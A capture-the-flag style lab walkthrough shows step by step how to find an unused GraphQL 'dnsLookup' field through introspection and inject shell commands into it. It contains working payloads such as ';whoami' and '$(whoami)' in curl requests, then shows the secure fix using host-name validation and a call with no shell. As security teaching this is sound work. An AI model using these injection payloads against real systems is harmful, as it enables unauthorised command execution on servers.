# Walkthrough — Ops console GraphQL: a lookup found by introspection

**Account:** `marcus.chen` (Operator) · **API:** GraphQL, `http://127.0.0.1:8480/graphql` ·
**Worker:** `dns-gql-01` (Debian, `/bin/sh` = dash)

## 1. Get a key and talk to the GraphQL endpoint

1. Sign in to NexaOps as `marcus.chen` and open **Developers**. Copy your API key; the GraphQL endpoint is listed
   there.

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...        # your key
   export NX=http://127.0.0.1:8480
   curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" -H 'Content-Type: application/json' \
     -d '{"query": "{ me { username role } }"}' "$NX/graphql"
   ```

   Every GraphQL request is a `POST` of a JSON object with a `query` string (and optionally `variables`).

## 2. Ask the schema what it can do

2. Introspection is on. List every query field with its arguments:

   ```bash
   curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" -H 'Content-Type: application/json' \
     -d '{"query": "{ __schema { queryType { fields { name description args { name type { name kind ofType { name } } } } } } }"}' \
     "$NX/graphql" | python3 -m json.tool
   ```

   Besides `me`, `sites`, `hosts` and `host` — the fields the console uses — there is
   `dnsLookup(name: String!, type: String = "A")`: "Resolve a name with the core datacenter resolver (used by the
   runbook tooling)". No page in NexaOps calls it.

## 3. Use the field normally

3. ```bash
   curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" -H 'Content-Type: application/json' \
     -d '{"query": "{ dnsLookup(name: \"db-01.nexaops.internal\") { resolver answers } }"}' "$NX/graphql"
   ```

   `answers` is the raw `nslookup` output, one line per item (`Server:`, `Name:`, `Address:`) — a program runs on
   the resolver node with your name in its command line.

## 4. Test for a shell

4. A variable keeps the JSON quoting simple:

   ```bash
   curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" -H 'Content-Type: application/json' \
     -d '{"query": "query($n: String!) { dnsLookup(name: $n) { answers } }",
          "variables": {"n": "db-01.nexaops.internal;echo nexaops-$((6*7))"}}' "$NX/graphql"
   ```

   The last answer is `nexaops-42`: arithmetic expansion only happens in a shell.

## 5. Execute the objective

5. ```bash
   curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" -H 'Content-Type: application/json' \
     -d '{"query": "{ dnsLookup(name: \"db-01.nexaops.internal;whoami\") { answers } }"}' "$NX/graphql"
   ```

   The last answer is `svc-agent`. `|whoami`, a newline (`\n` in JSON) and `$(whoami).nexaops.internal` work too.

The same request as raw HTTP:

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:8480
Authorization: Bearer nxo_live_...
Content-Type: application/json

{"query": "{ dnsLookup(name: \"db-01.nexaops.internal;whoami\") { answers } }"}
```

## How completion is detected

`whoami` on the worker is an audit wrapper: it records the call and the request it belongs to. The Academy marks
the lab solved when `dns-gql-01` reports a `whoami` execution inside a `gql.dns` operation in vulnerable mode.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure**.
2. `dnsLookup(name: "db-01.nexaops.internal")` still works.
3. `dnsLookup(name: "db-01.nexaops.internal;whoami")` now answers `"dnsLookup": null` with the error
   `name must be a host name or IP address.`

## Why the fix works

```python
name = require_host(name)                                      # RFC 1123 host name (or an IP for PTR)
ctx.run(["nslookup", f"-type={rtype}", name])                  # execve(): no shell
```

GraphQL types say what shape a value has (`String!`), not what it may contain. The resolver has to validate the
content itself — and a field nobody uses is attack surface until it is removed from the schema.
